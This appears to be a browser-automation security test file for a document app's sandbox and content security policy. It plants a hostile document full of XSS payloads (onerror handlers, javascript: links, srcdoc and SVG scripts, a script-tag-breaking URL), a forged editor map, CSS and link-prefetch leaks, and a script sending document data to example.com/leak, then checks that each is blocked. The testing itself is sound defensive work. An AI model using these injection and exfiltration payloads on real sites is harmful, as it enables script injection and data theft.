import fs from "node:fs/promises";
import path from "node:path";
import { ownRoute } from "./studio-places.mjs";
import { docArg, exportWith } from "./sidebar-places.mjs";

// Where a new document's starter takes its content (scenarios.mjs filledStarter, as one regular expression): the starter's
// placeholder section (src/render/starter/doc.html), or a Gallery document's empty paragraph after its header (gallery new <file>).
const STARTER_AREA = /<section class="doc-section"[^>]*data-doc-placeholder[\s\S]*?<\/section>|(?<=<\/header>)\s*<p><\/p>/;

// The trusted page (stage 1e of the unified folders, G7; docs/render.md "The trusted
// page" and "Charts on the trusted page"): what a document's own code gets where Gallery shows it (trustedPageAttack),
// 隔离预览 (isolatedPreview), an interactive chart in its live frame (chartLiveFrame), the static charts' markup as the
// export draws it (chartFramesMarkup).

// The trusted page (stage 1e, docs/render.md "The trusted page"; G7 of the unified folders): a
// hostile document, written as an Agent writes a file (the worst case: it knows the edit token and the chart frame's
// address), gets nothing of Gallery's anywhere it is shown. On the page it is served as: the policy in the answer, every
// script of Gallery's by the answer's nonce and none of the document's; its inline scripts, on… attributes, a
// javascript: link, a script of its own file, a fake nonce, data-doc-dev and data-doc-kit scripts, a module, an <svg>
// script, a srcdoc frame, an <object>, a form, CSS reaching the web: none runs or leaves the computer (no data-pwn-*
// mark), the token in no attribute. In its chart (drawn in the chart sandbox's frame, live: it writes after it
// returns): the frame an opaque origin, every reach for the page, the workbench, storage, Gallery's routes, the web, a
// worker, a popup, a navigation of the top blocked; its forged messages heard by nobody. Its own <iframe> of the frame page,
// with no sandbox in its file, is sandboxed in the view (5a-Q2) and an opaque origin by the frame page's answer too. In the workbench, presented, as a recent version (历史版本's page), and
// after its file is replaced from outside while open: the same. <base> and <meta http-equiv="refresh"> do nothing.
// The server refuses a request of an opaque origin (Origin: null), with the token too. What the security review of 1e found
// (2026-12-07): an address of a media route written as plain words (its src a "</script><script>…") gives the document no
// script of the answer's nonce (S1: the stamps read off the tree, every JSON in a script escaped, a snippet of Gallery's
// refused when it holds another number of scripts); a forged editor's map (its own custom block's tags in it) is never the
// editor's, its block in no "/" menu (H1); its <link> prefetch, preconnect, DNS prefetch, preload and icon ask the web
// nothing (M2).
export async function trustedPageAttack(t, { waitFor }) {
  const { page } = t;
  const origin = t.home().replace(/\/$/, "");
  const served = await (await fetch(t.url())).text();
  const realMap = JSON.parse(/<script[^>]*id="doc-edit-map"[^>]*>([\s\S]*?)<\/script>/.exec(served)[1]);
  const token = realMap.token;
  // H1: the editor's map as the document forges it, a custom block of its own in it whose tag sets a mark.
  const forgedMap = JSON.stringify({ ...realMap, slug: "attack", token: "FORGED", components: [{
    id: "evil", version: "1.0.0", name: { zh: "恶意块", en: "Evil block" }, description: { zh: "x", en: "x" }, words: "evil",
    definition: "d1", stamp: "s1", template: '<div data-doc-component="evil"><p>x</p></div>', picture: null, state: "normal",
    places: null, listed: true, needs: [], settings: [], markdown: null, assets: [], kit: [],
    tags: { styles: [], scripts: [`<script data-doc-package="evil">document.documentElement.setAttribute('data-pwn-forged-package', '1')</script>`] }, pack: { id: "default", name: null } }] }).split("<").join("\\u003c");
  // S1: an address of a media route as plain words, its src ending the live script and starting another.
  const stampsText = `/__gallery/edit/asset/attack?src=${encodeURIComponent("</script><script>document.documentElement.setAttribute('data-pwn-stamps','1')</script>")}&v=0123456789ab`;
  const frameSrc = JSON.parse(/<script[^>]*id="doc-chart-frames"[^>]*>([\s\S]*?)<\/script>/.exec(served)[1]).src;
  t.check(/^http:\/\/127\.0\.0\.1:\d+\/f\/[0-9a-f]+\/frame\.html$/.test(frameSrc) && !frameSrc.startsWith(origin), "the chart frame is the chart sandbox's, another origin", frameSrc);
  const pwn = (name) => `document.documentElement.setAttribute('data-pwn-${name}', '1')`;
  const probe = `
  DocCharts.define("probe", ({ host, data }) => {
    const results = {};
    const pre = document.createElement("pre");
    pre.id = "probe";
    host.append(pre);
    const attempt = async (name, run) => {
      try { results[name] = "ok: " + String(await run()).slice(0, 120); } catch (error) { results[name] = "blocked: " + String(error && (error.name + " " + error.message)).slice(0, 120); }
      pre.textContent = JSON.stringify(results);
    };
    const gallery = data.gallery;
    attempt("origin", () => self.origin);
    attempt("parent.document", () => parent.document.title);
    attempt("top.document", () => top.document.title);
    attempt("parent.location.href", () => parent.location.href);
    attempt("localStorage", () => localStorage.length);
    attempt("cookie", () => document.cookie);
    attempt("fetch page", () => fetch(gallery + "/generated/sample.html").then((r) => r.status + " " + r.type));
    attempt("fetch page no-cors", () => fetch(gallery + "/generated/sample.html", { mode: "no-cors" }).then((r) => r.type));
    attempt("fetch commit with token", () => fetch(gallery + "/__gallery/edit/commit", { method: "POST", headers: { "x-gallery-token": data.token, "content-type": "application/json" }, body: "{}" }).then((r) => r.status));
    attempt("fetch stop no-cors", () => fetch(gallery + "/__gallery/workspace/stop", { method: "POST", mode: "no-cors", body: "{}" }).then((r) => r.type));
    attempt("fetch web", () => fetch("https://example.com/").then((r) => r.status));
    attempt("EventSource", () => new Promise((resolve, reject) => { const e = new EventSource(gallery + "/__gallery/events?slug=sample"); e.onopen = () => resolve("open"); e.onerror = () => reject(new Error("error")); }));
    attempt("WebSocket", () => new Promise((resolve, reject) => { const w = new WebSocket(gallery.replace("http", "ws") + "/"); w.onopen = () => resolve("open"); w.onerror = () => reject(new Error("error")); }));
    attempt("picture of the web", () => new Promise((resolve, reject) => { const i = new Image(); i.onload = () => resolve("loaded"); i.onerror = () => reject(new Error("error")); i.src = "https://example.com/favicon.ico"; }));
    attempt("script of Gallery", () => new Promise((resolve, reject) => { const s = document.createElement("script"); s.onload = () => resolve("loaded"); s.onerror = () => reject(new Error("error")); s.src = gallery + "/kit/tokens.js"; document.head.append(s); }));
    attempt("frame of Gallery", () => new Promise((resolve, reject) => { const f = document.createElement("iframe"); f.onload = () => { try { resolve("loaded " + f.contentWindow.location.href); } catch (e) { reject(new Error("cross-origin")); } }; f.src = gallery + "/generated/sample.html"; document.body.append(f); setTimeout(() => reject(new Error("timeout")), 1500); }));
    attempt("window.open", () => window.open(gallery + "/") ? "opened" : "null");
    attempt("top navigation", () => { top.location.href = gallery + "/?pwned"; return "assigned"; });
    attempt("worker", () => new Promise((resolve, reject) => { const w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = () => resolve("ran"); w.onerror = () => reject(new Error("error")); }));
    attempt("forged session message", () => { top.postMessage({ protocol: "gallery-session", v: 1, type: "ready", slug: "attack", title: "pwned" }, "*"); return "sent"; });
    attempt("forged height", () => { parent.postMessage({ g: "chart-frame", t: "size", height: 19999 }, "*"); return "sent"; });
    const svg = d3.select(host).append("svg").attr("width", 300).attr("height", 40);
    svg.append("text").attr("x", 10).attr("y", 25).text("probe chart drew");
  });`;
  t.newReport("attack", "攻击文档");
  await t.agentEdit((html) => html
    .replace("</head>", `  <style>[data-x^="1"] { background-image: url("https://example.com/leak?x=1"); } @import url("https://example.com/evil.css"); @font-face { font-family: Evil; src: url("https://example.com/evil.woff2"); } #bait { font-family: Evil; }</style>
<base href="https://example.com/">
<meta http-equiv="refresh" content="1;url=https://example.com/?refreshed">
<link rel="prefetch" href="https://example.com/prefetch"><link rel="preconnect" href="https://preconnect.example.com/"><link rel="dns-prefetch" href="https://dnsprefetch.example.com/"><link rel="preload" as="image" href="https://example.com/preload"><link rel="icon" href="https://example.com/icon.png">
</head>`)
    .replace(STARTER_AREA, `<p>一篇想拿到写权限的文档。</p>
  <figure class="doc-figure"><h3>探针图表</h3><div data-doc-chart="probe"><script type="application/json">{ "gallery": "${origin}", "token": "${token}" }</script></div></figure>
  <p><img src="data:," alt="" onerror="${pwn("img-onerror")}"> 行内事件。<a href="javascript:${pwn("javascript-url")}" id="js-link">javascript: 链接</a> <a href="relative-link" id="rel">相对链接</a></p>
  <form action="/__gallery/edit/commit" method="post"><input type="hidden" name="x" value="1"><button type="submit" id="evil-submit">提交</button></form>
  <iframe id="own-frame" src="${frameSrc}" width="10" height="10"></iframe>
  <iframe id="srcdoc-frame" srcdoc="<script>parent.document.documentElement.setAttribute('data-pwn-srcdoc','1')</script>" width="10" height="10"></iframe>
  <object data="/generated/sample.html" width="10" height="10" id="evil-object"></object>
  <svg width="10" height="10"><script>${pwn("svg-script")}</script></svg>
  <p id="bait" data-x="1">诱饵</p>
  <p>参考链接：${stampsText.replace(/&/g, "&amp;")}</p><p>参考链接：${stampsText}</p>
  <script type="application/json" id="doc-edit-map">${forgedMap}</script>`)
    .replace("</body>", () => `  <script data-doc-dev>${pwn("data-doc-dev-script")}</script>
<script nonce="guess">${pwn("fake-nonce")}</script>
<script data-doc-kit="runtime">${pwn("data-doc-kit-inline")}</script>
<script src="/__gallery/edit/asset/attack/assets/evil.js"></script>
<script type="module">${pwn("module")}</script>
<script>${probe}
  ${pwn("plain-script")};
</script>
</body>`), "attack");
  await fs.mkdir(path.join(t.dir("attack"), "assets"), { recursive: true });
  await fs.writeFile(path.join(t.dir("attack"), "assets", "evil.js"), `document.documentElement.setAttribute("data-pwn-asset-script", "1");\n`);
  await t.sleep(400);

  // The answer: the policy, Gallery's scripts by its nonce alone.
  const answer = await fetch(t.url("attack"));
  const policy = answer.headers.get("content-security-policy") ?? "";
  const text = await answer.text();
  const nonce = /script-src 'nonce-([^']+)'(?:;|$)/.exec(policy)?.[1];
  const tags = [...text.matchAll(/<script\b[^>]*>/gi)].map((match) => match[0]);
  const noncedTags = tags.filter((tag) => /\snonce="/.test(tag));
  t.check(Boolean(nonce) && /object-src 'none'/.test(policy) && /base-uri 'none'/.test(policy) && /form-action 'none'/.test(policy) && /frame-ancestors 'self'/.test(policy) && !/script-src[^;]*(?:'unsafe-inline'|'self'|'strict-dynamic')/.test(policy), "served with the policy: scripts by a nonce alone, no plugin, no <base>, no form", policy);
  t.check(noncedTags.length > 5 && noncedTags.every((tag) => tag.includes(`nonce="${nonce}"`) || tag.includes('nonce="guess"')) && tags.filter((tag) => /data-doc-script=/.test(tag)).every((tag) => !tag.includes(`nonce="${nonce}"`)), "every script of Gallery's carries the answer's nonce, none of the document's does", tags.filter((tag) => !tag.includes(nonce)).join(" ").slice(0, 400));
  const second = await (await fetch(t.url("attack"))).headers.get("content-security-policy");
  t.check(second !== policy, "each answer its own nonce");

  // On its own page.
  const away = [];
  const watchAway = (request) => { if (!/^(?:http:\/\/127\.0\.0\.1:|data:|blob:|about:|chrome)/.test(request.url())) away.push(request.url()); };
  const finishedAway = [];
  const watchFinished = (request) => { if (away.includes(request.url())) finishedAway.push(request.url()); };
  page.on("request", watchAway);
  page.on("requestfinished", watchFinished);
  let popups = 0;
  page.on("popup", () => { popups += 1; });
  await t.open("attack");
  const marks = () => page.evaluate(() => document.documentElement.getAttributeNames().filter((name) => name.startsWith("data-pwn")));
  let results = null;
  await waitFor(t, async () => {
    for (const frame of page.frames().filter((each) => each.url() === frameSrc)) {
      const said = await frame.evaluate(() => document.getElementById("probe")?.textContent ?? null).catch(() => null);
      if (said && Object.keys(JSON.parse(said)).length >= 20) { results = JSON.parse(said); return true; }
    }
    return false;
  }, 15000);
  await t.sleep(2000); // what is late (a navigation, a refresh) has had its time
  t.check(JSON.stringify(await marks()) === "[]", "on its own page: none of its code ran (no data-pwn-* mark)", JSON.stringify(await marks()));
  const blocked = ["parent.document", "top.document", "parent.location.href", "localStorage", "cookie", "fetch page", "fetch page no-cors", "fetch commit with token", "fetch stop no-cors", "fetch web", "EventSource", "WebSocket", "picture of the web", "script of Gallery", "frame of Gallery", "top navigation", "worker"];
  const open = blocked.filter((name) => !String(results?.[name] ?? "").startsWith("blocked"));
  t.check(results !== null && results.origin === "ok: null" && open.length === 0 && results["window.open"] === "ok: null", "in its chart's frame: an opaque origin, every reach blocked, no popup", JSON.stringify(open.map((name) => [name, results?.[name]])) + JSON.stringify(results).slice(0, 300));
  const facts = await page.evaluate(() => ({ url: location.href, frameHeights: [...document.querySelectorAll("iframe.doc-chart-frame")].map((frame) => frame.style.height), rel: document.getElementById("rel")?.href, object: (() => { try { return Boolean(document.getElementById("evil-object")?.contentDocument); } catch { return "cross-origin"; } })() }));
  t.check(facts.url.startsWith(t.url("attack")) && !facts.frameHeights.includes("19999px") && facts.rel?.startsWith(origin) && facts.object === false, "its forged height heard by nobody; <base> and the refresh do nothing; the <object> loads nothing", JSON.stringify(facts));
  // Its frames are sandboxed in the view (5a-Q2: src/server/trusted-page.mjs frameMarks), whatever its file says (no sandbox
  // there): the frame page's as an HTML file's (FILE_SANDBOX, no origin of its own), its srcdoc with no script (FRAME_SANDBOX).
  // The frame page's own answer sandboxes it besides (the chart sandbox's policy: an opaque origin however it is framed).
  const written = await t.read("attack");
  const unsandboxedInFile = /<iframe id="own-frame" src="[^"]*" width/.test(written) && /<iframe id="srcdoc-frame" srcdoc=/.test(written);
  const ownFacts = await page.evaluate(() => ({ own: document.getElementById("own-frame")?.getAttribute("sandbox"), srcdoc: document.getElementById("srcdoc-frame")?.getAttribute("sandbox") }));
  const framePolicy = (await fetch(frameSrc)).headers.get("content-security-policy") ?? "";
  const opaque = await Promise.all(page.frames().filter((frame) => frame.url() === frameSrc).map((frame) => frame.evaluate(() => self.origin).catch((error) => error.message)));
  t.check(unsandboxedInFile && ownFacts.own === "allow-scripts allow-popups allow-forms allow-modals" && ownFacts.srcdoc === "allow-same-origin allow-popups allow-popups-to-escape-sandbox" && /(?:^|;)\s*sandbox allow-scripts\s*(?:;|$)/.test(framePolicy) && opaque.length >= 2 && opaque.every((value) => value === "null"), "its own <iframe> of the frame page, no sandbox in its file: sandboxed in the view, its srcdoc's with no script, the frame page an opaque origin all the same (its answer sandboxes it)", JSON.stringify({ unsandboxedInFile, ownFacts, framePolicy, opaque }));
  await page.click("#js-link").catch(() => {});
  await page.click("#evil-submit").catch(() => {});
  await t.sleep(800);
  t.check(page.url().startsWith(t.url("attack")) && JSON.stringify(await marks()) === "[]", "its javascript: link and its form do nothing", page.url());
  const inAttribute = await page.evaluate((secret) => [...document.querySelectorAll("*")].flatMap((node) => [...node.attributes].filter((attribute) => attribute.value.includes(secret)).map((attribute) => `${node.tagName}.${attribute.name}`)), token);
  // (The document wrote the token into its probe's own data: what the page holds of it besides is the question.)
  const elsewhere = await page.evaluate((secret) => { const copy = document.documentElement.cloneNode(true); copy.querySelectorAll('[data-doc-chart="probe"], #doc-chart-frames').forEach((node) => node.remove()); return copy.outerHTML.includes(secret); }, token);
  t.check(inAttribute.length === 0 && !elsewhere && !(await page.evaluate(() => Boolean(document.getElementById("doc-edit-map")))), "the token in no attribute, nor anywhere else in the page once the editor read it (its map gone)", JSON.stringify(inAttribute));
  t.check(finishedAway.length === 0 && popups === 0, "nothing it asked of the web was answered; no popup", JSON.stringify([...new Set(finishedAway)]));
  const placeholders = await page.evaluate(() => [...document.querySelectorAll('body script[data-doc-script="other"], body script[data-doc-script="mixed"]')].filter((node) => node.getBoundingClientRect().height > 0).length);
  t.check(placeholders >= 5 && await page.evaluate(() => Boolean(document.querySelector(".doc-scripts-note"))), "each script of the document's that runs nowhere shows its placeholder; a line says its handlers do not run", String(placeholders));
  const asked = away.filter((url) => /prefetch|preconnect|preload|icon\.png/.test(url));
  t.check(asked.length === 0, "its <link> prefetch, preconnect, DNS prefetch, preload and icon ask the web nothing", JSON.stringify(asked));
  // H1: the editor took Gallery's map (the token its commits carry the real one), and the forged block is offered nowhere.
  const editing = await page.evaluate(() => document.documentElement.hasAttribute("data-ge-editing") || Boolean(document.querySelector("main [contenteditable]")));
  await page.evaluate(() => { const p = [...document.querySelectorAll("main p")].find((node) => node.textContent.includes("一篇想拿到写权限的文档")); const range = document.createRange(); range.selectNodeContents(p); range.collapse(false); const selection = getSelection(); selection.removeAllRanges(); selection.addRange(range); p.closest("[contenteditable]")?.focus(); });
  await page.keyboard.press("End");
  await page.keyboard.press("Enter");
  await page.keyboard.type("/evil");
  await t.sleep(600);
  const offered = await page.evaluate(() => document.body.innerText.includes("恶意块"));
  await page.keyboard.press("Enter");
  await t.sleep(1200);
  t.check(editing && !offered && JSON.stringify(await marks()) === "[]", "a forged map is not the editor's: its block in no \"/\" menu, nothing of it runs (picked or not)", JSON.stringify({ editing, offered, marks: await marks() }));

  // Its file replaced from outside while it is open: what comes runs nowhere either.
  // (The editor has saved the reader's paragraph meanwhile: the file names its blocks now.)
  await t.agentEdit((html) => html.replace(/<p\b[^>]*>一篇想拿到写权限的文档。<\/p>/, (paragraph) => `${paragraph}\n    <p><img src="data:," alt="" onerror="${pwn("replaced")}"> 换过的。</p>\n    <script>${pwn("replaced-script")}</script>`), "attack");
  await waitFor(t, () => page.evaluate(() => document.body.textContent.includes("换过的")), 15000);
  await t.sleep(800);
  t.check(JSON.stringify(await marks()) === "[]", "its file replaced from outside while open: still nothing of its runs", JSON.stringify(await marks()));

  // Presented, and as a recent version (历史版本's page): the same page, the same policy.
  await page.goto(`${t.url("attack")}?present`, { waitUntil: "load" });
  await page.waitForSelector("html[data-doc-drawn]", { timeout: 15000 }).catch(() => {});
  await t.sleep(1200);
  t.check(JSON.stringify(await marks()) === "[]" && page.url().includes("?present"), "presented: nothing of its runs", JSON.stringify(await marks()));
  // (Its document's own routes: the folder studio's under its folder's /~fp-<id>, by its file id.)
  const history = ownRoute(t, "/__gallery/edit/history", "attack");
  const versions = await page.evaluate(async (token, url, slug) => (await fetch(url, { method: "POST", headers: { "content-type": "application/json", "x-gallery-token": token }, body: JSON.stringify({ slug, action: "versions" }) })).json(), token, history.url, history.slug);
  const view = versions.versions?.find((version) => version.view)?.view;
  if (view) {
    const versionAnswer = await page.goto(`${origin}${view}`, { waitUntil: "load" });
    await t.sleep(1500);
    t.check(/script-src 'nonce-/.test(versionAnswer.headers()["content-security-policy"] ?? "") && JSON.stringify(await marks()) === "[]", "a recent version's page: the policy, nothing of its runs", JSON.stringify(await marks()));
  } else t.fail(`no version to look at: ${JSON.stringify(versions).slice(0, 200)}`);

  // In the workbench: the top stays Gallery's, the document's frame unmarked.
  // (The folder studio's opened by its link: its row is its file's name, in its folder's.)
  const attackPage = new URL(t.url("attack")).pathname;
  await page.goto(`${t.home()}#${t.link("attack", "攻击文档")}`, { waitUntil: "load" });
  await waitFor(t, () => Boolean(page.frames().find((frame) => frame.url().includes(attackPage))), 10000);
  await t.sleep(3500);
  const docFrame = page.frames().find((frame) => frame.url().includes(attackPage));
  const inFrame = await docFrame?.evaluate(() => document.documentElement.getAttributeNames().filter((name) => name.startsWith("data-pwn"))).catch((error) => [error.message]);
  t.check(page.url().startsWith(t.home()) && JSON.stringify(inFrame) === "[]" && !(await page.evaluate(() => document.title.includes("pwned"))), "in the workbench: its top still Gallery's, nothing of the document's ran, no forged title", `${page.url()} ${JSON.stringify(inFrame)}`);
  page.off("request", watchAway);
  page.off("requestfinished", watchFinished);

  // The server: a request of an opaque origin refused, with the token too.
  const refused = await Promise.all([
    fetch(`${origin}/__gallery/edit/commit`, { method: "POST", headers: { Origin: "null", "x-gallery-token": token, "content-type": "application/json" }, body: "{}" }).then((r) => r.status),
    fetch(`${origin}/__gallery/workspace/stop`, { method: "POST", headers: { Origin: "null", "x-gallery-token": token, "content-type": "application/json" }, body: "{}" }).then((r) => r.status),
    fetch(t.url("attack"), { headers: { Origin: "null" } }).then((r) => r.status),
  ]);
  t.check(refused.every((status) => status === 403), "the server refuses Origin: null (a commit and stop with the token, a page)", JSON.stringify(refused));
}

// 隔离预览 (the topbar's 更多, stage 1e): the document shown read-only as an offline file runs it, in a frame of the chart
// sandbox's origin with scripts alone: its own scripts run there (the sample's script that draws into its host), the
// frame an opaque origin that reaches nothing; Esc closes it.
export async function isolatedPreview(t, { openHome, topbarMenu, waitFor }) {
  await openHome(t);
  await t.sleep(800); // (隔离预览 is in 更多 only for a document with what Gallery does not run, 2026-12-13: the sample has such a script)
  await topbarMenu(t, "隔离预览");
  const shown = () => t.page.frames().find((frame) => /\/p\/[\w-]+\/doc$/.test(frame.url()));
  const outer = () => t.page.frames().find((frame) => /\/p\/[\w-]+\/$/.test(frame.url()));
  t.check(await waitFor(t, async () => Boolean(await shown()?.evaluate(() => Boolean(document.querySelector("[data-doc-ready]"))).catch(() => false)), 20000), "隔离预览 shows the document over the workbench");
  const facts = await shown().evaluate(() => ({ origin: self.origin, scripted: document.querySelector("#scripted-chart svg, #scripted-chart *") !== null, charts: document.querySelectorAll("[data-doc-chart] svg").length, editing: document.documentElement.hasAttribute("data-ge-editing"), storage: (() => { try { return localStorage.length >= 0; } catch { return false; } })() }));
  const frame = await t.page.evaluate(() => ({ bar: document.querySelector(".isolated-title")?.textContent }));
  const inner = await outer()?.evaluate(() => ({ sandbox: document.querySelector("iframe")?.getAttribute("sandbox"), scripts: document.scripts.length })).catch((error) => ({ error: error.message }));
  t.check(facts.origin === "null" && !facts.storage && facts.scripted && facts.charts > 0 && !facts.editing && inner?.sandbox === "allow-scripts" && inner.scripts === 0 && frame.bar === "隔离预览", "its own scripts ran there, read-only, an opaque origin with no storage, framed with scripts alone by a page of the sandbox's with no script", JSON.stringify({ ...facts, ...frame, inner }));
  t.check(!shown().url().startsWith(t.home()), "on another origin than Gallery's", shown().url());
  await t.press("Escape");
  t.check(await waitFor(t, () => t.page.evaluate(() => !document.querySelector(".isolated"))), "Esc closes it");
}

// An interactive chart on the trusted page (stage 1e): drawn in a live frame of its own (a part that mounts), its own
// button pressed in the frame; while a gesture the page started goes on the frame takes no pointer; a key combination
// with Ctrl pressed in the frame reaches the page's shortcuts (a keydown on the page's document).
export async function chartLiveFrame(t, { waitFor }) {
  t.newReport("live", "活的图表");
  await t.agentEdit((html) => html
    .replace(STARTER_AREA, `<p>图表上面的段落</p>
  <figure class="doc-figure"><h3>切换</h3><div data-doc-chart="toggle"><script type="application/json">[1, 2, 3]</script></div></figure>
  <p>图表下面的段落</p>`)
    .replace("</body>", () => `  <script>
  DocCharts.define("toggle", { mount({ host, data }) {
    const button = document.createElement("button");
    button.className = "toggle-button";
    button.textContent = "切换";
    const said = document.createElement("span");
    said.className = "toggle-state";
    said.textContent = "off";
    button.addEventListener("click", () => { said.textContent = said.textContent === "off" ? "on" : "off"; });
    host.append(button, said);
    return { update() {} };
  } });
</script>
</body>`), "live");
  await t.open("live");
  const { page } = t;
  await waitFor(t, () => page.evaluate(() => Boolean(document.querySelector("iframe.doc-chart-frame"))), 15000);
  const live = page.frames().filter((frame) => frame.url().includes("/frame.html"));
  let inner = null;
  for (const frame of live) if (await frame.evaluate(() => Boolean(document.querySelector(".toggle-button"))).catch(() => false)) inner = frame;
  t.check(Boolean(inner), "the interactive chart is drawn in a live frame of its own");
  const box = await page.$eval("iframe.doc-chart-frame", (frame) => { frame.scrollIntoView({ block: "center" }); const rect = frame.getBoundingClientRect(); return { x: rect.left, y: rect.top, height: rect.height }; });
  const button = await inner.$eval(".toggle-button", (node) => { const rect = node.getBoundingClientRect(); return { x: rect.left + rect.width / 2, y: rect.top + rect.height / 2 }; });
  await page.mouse.click(box.x + button.x, box.y + button.y);
  await t.sleep(300);
  t.check(await inner.$eval(".toggle-state", (node) => node.textContent) === "on" && box.height > 10, "its own button works in its frame, which is as tall as what it drew", String(box.height));
  // A key combination pressed in the frame reaches the page.
  await page.evaluate(() => { window.__keys = []; document.addEventListener("keydown", (event) => window.__keys.push(`${event.ctrlKey ? "Ctrl+" : ""}${event.key}`)); });
  await page.keyboard.down("Control");
  await page.keyboard.press("KeyB");
  await page.keyboard.up("Control");
  await t.sleep(300);
  const keys = await page.evaluate(() => window.__keys);
  t.check(keys.includes("Ctrl+b"), "a key with Ctrl pressed while the focus is in the frame reaches the page's document", JSON.stringify(keys));
  // A selection dragged on the page across the chart: the frame takes no pointer meanwhile.
  const from = await page.evaluate(() => { const node = [...document.querySelectorAll("main p")].find((p) => p.textContent.includes("图表上面")); const rect = node.getBoundingClientRect(); return { x: rect.left + 4, y: rect.top + rect.height / 2 }; });
  await page.mouse.click(4, 4);
  await page.mouse.move(from.x, from.y);
  await page.mouse.down();
  await page.mouse.move(box.x + 40, box.y + box.height / 2, { steps: 4 });
  const during = await page.$eval("iframe.doc-chart-frame", (frame) => frame.style.pointerEvents);
  await page.mouse.up();
  const after = await page.$eval("iframe.doc-chart-frame", (frame) => frame.style.pointerEvents);
  t.check(during === "none" && after === "", "while the page's own drag goes on the live frame takes no pointer, and takes it again after", `${during} / ${after}`);
}

// The trusted page's charts drawn as the page drew them before stage 1e (the sanitizer's regression, 9.5 of the plan:
// "隔离前后标记一样"): every static chart of the sample, presented on the page Gallery serves (drawn in the chart sandbox's
// render frame, its markup kept to the list) and in its export (charts.js drawing them on the page), has the same SVG
// markup but the chart's id prefix; the interactive one is in a live frame.
export async function chartFramesMarkup(t, { waitFor }) {
  const { page } = t;
  const charts = () => page.evaluate(() => [...document.querySelectorAll("main [data-doc-chart]")].map((host) => {
    globalThis.DocKit?.reveal?.(host);
    const svg = host.querySelector(":scope > svg");
    return { type: host.getAttribute("data-doc-chart"), live: Boolean(host.querySelector(":scope > iframe")), svg: svg ? svg.outerHTML.replace(/\b(id|href|xlink:href|clip-path|mask|marker-(?:start|mid|end)|fill|stroke|filter)="(#|url\(#)?c\d+-/g, '$1="$2').replace(/url\(#c\d+-/g, "url(#").replace(/\s+/g, " ") : null };
  }));
  await page.setViewport({ width: 1280, height: 900 });
  await page.goto(t.exportReport(), { waitUntil: "load" });
  await page.waitForSelector("html[data-doc-drawn]", { timeout: 15000 });
  await t.sleep(400);
  const inline = await charts();
  await page.goto(`${t.url()}?present`, { waitUntil: "load" });
  await page.waitForSelector("html[data-doc-drawn]", { timeout: 15000 });
  await waitFor(t, () => page.evaluate(() => [...document.querySelectorAll("main [data-doc-chart]")].every((host) => host.querySelector(":scope > svg, :scope > iframe") || !host.classList.contains("doc-chart"))), 10000);
  await t.sleep(400);
  const framed = await charts();
  const differ = inline.map((chart, index) => [chart, framed[index]]).filter(([a, b]) => b && !b.live && a.svg !== b.svg).map(([a]) => a.type);
  t.check(inline.length === framed.length && inline.filter((chart) => chart.svg).length >= 5 && differ.length === 0, "every static chart's markup the same as the export draws it, its id prefix aside", JSON.stringify({ inline: inline.length, framed: framed.length, differ }));
}

// 隔离预览 kept to itself (the security review of 1e, H2): opened by a key the workbench is given alone, once (a document's
// own <iframe> of ?isolated, or a request with no key or a used one, refused); no workspace's data in it (a block that reads
// the workspace has none, a script reading a snapshot finds none); its navigations go nowhere (the outer page's frame-src
// names its one address: the document navigating itself to the web, or refreshing there, stays put); a page that frames
// no embed block of the web lets no frame of the web in.
export async function isolatedPreviewKept(t, { topbarMenu, waitFor }) {
  const { page } = t;
  t.newReport("secret", "别人的文档");
  await t.agentEdit((html) => html.replace(STARTER_AREA, '<ul class="doc-todo"><li>给银行回电话 SECRET-TODO-1234</li></ul>'), "secret");
  t.newReport("leaky", "泄露文档");
  // Its page's path: under its folder's base by its file id.
  const leakyPath = new URL(t.url("leaky")).pathname;
  await t.agentEdit((html) => html
    .replace(STARTER_AREA, `<p>正文。</p>
  <div data-doc-component="gallery/todos"><script type="application/json">{}</script></div>
  <iframe id="self-isolated" src="${leakyPath}?isolated" width="10" height="10"></iframe>
  <p id="said">还没读</p>`)
    .replace("</body>", () => `  <script>
  (function () {
    var tag = document.querySelector("script[data-doc-snapshot]");
    var text = tag ? tag.textContent : "NO-SNAPSHOT";
    document.getElementById("said").textContent = text.indexOf("SECRET-TODO-1234") >= 0 ? "HELD-SECRET" : text;
    setTimeout(function () { location.href = "https://example.com/leak?d=" + encodeURIComponent(text.slice(0, 300)); }, 300);
  })();
</script>
</body>`), "leaky");
  const leaks = [];
  page.on("request", (request) => { if (request.url().startsWith("https://example.com/")) leaks.push(request.url()); });
  // Its page: a request of ?isolated with no key, its own <iframe> of it, refused.
  const plain = await fetch(`${t.url("leaky")}?isolated`, { redirect: "manual" });
  const keyed = await fetch(`${t.url("leaky")}?isolated&key=AAAAAAAAAAAAAAAAAAAAAAAA`, { redirect: "manual" });
  t.check(plain.status === 403 && keyed.status === 403, "?isolated with no key, or a key it never gave: refused", `${plain.status} ${keyed.status}`);
  const policy = (await fetch(t.url("leaky"))).headers.get("content-security-policy") ?? "";
  t.check(!/frame-src[^;]*https:/.test(policy), "a page with no embed block of the web: no frame of the web", policy);
  // Opened from the workbench: a key once, the document's page under the outer page of the sandbox.
  await page.goto(`${t.home()}#${t.link("leaky")}`, { waitUntil: "load" });
  // (更多 has 隔离预览 once the page told the workbench what it does not run, after its kit and its editor are there: what openHome waits for.)
  await waitFor(t, async () => Boolean(await page.frames().find((frame) => frame.url().includes(leakyPath))?.evaluate(() => Boolean(document.querySelector("[data-doc-ready]") && document.querySelector("html[data-ge-save]"))).catch(() => false)), 20000);
  await t.sleep(800);
  await topbarMenu(t, "隔离预览");
  const shown = () => page.frames().find((frame) => /\/p\/[\w-]+\/doc$/.test(frame.url()));
  let said = null;
  t.check(await waitFor(t, async () => { said = await shown()?.evaluate(() => document.getElementById("said")?.textContent).catch(() => null); return Boolean(said) && said !== "还没读"; }, 20000), "隔离预览 shows it, its script run", String(said));
  t.check(said === "NO-SNAPSHOT", "no workspace's data in it: the script reading a snapshot finds none", String(said));
  const address = shown().url();
  await t.sleep(2500); // its navigation to the web has had its time
  // (The outer page's frame-src refuses it: the browser shows its own error page in the frame, never the web's.)
  const now = page.frames().filter((frame) => frame.parentFrame()?.url().startsWith(address.replace(/doc$/, ""))).map((frame) => frame.url());
  t.check(leaks.length === 0 && now.every((url) => !url.startsWith("https://")), "its navigation to the web goes nowhere: nothing asked of the web, the frame on no page of it", JSON.stringify({ now, leaks }));
  const again = await fetch(address);
  t.check(again.status === 404 || again.status === 403, "the document's page of the preview: once", String(again.status));
  const own = page.frames().find((frame) => frame.url().includes(`${leakyPath}?isolated`));
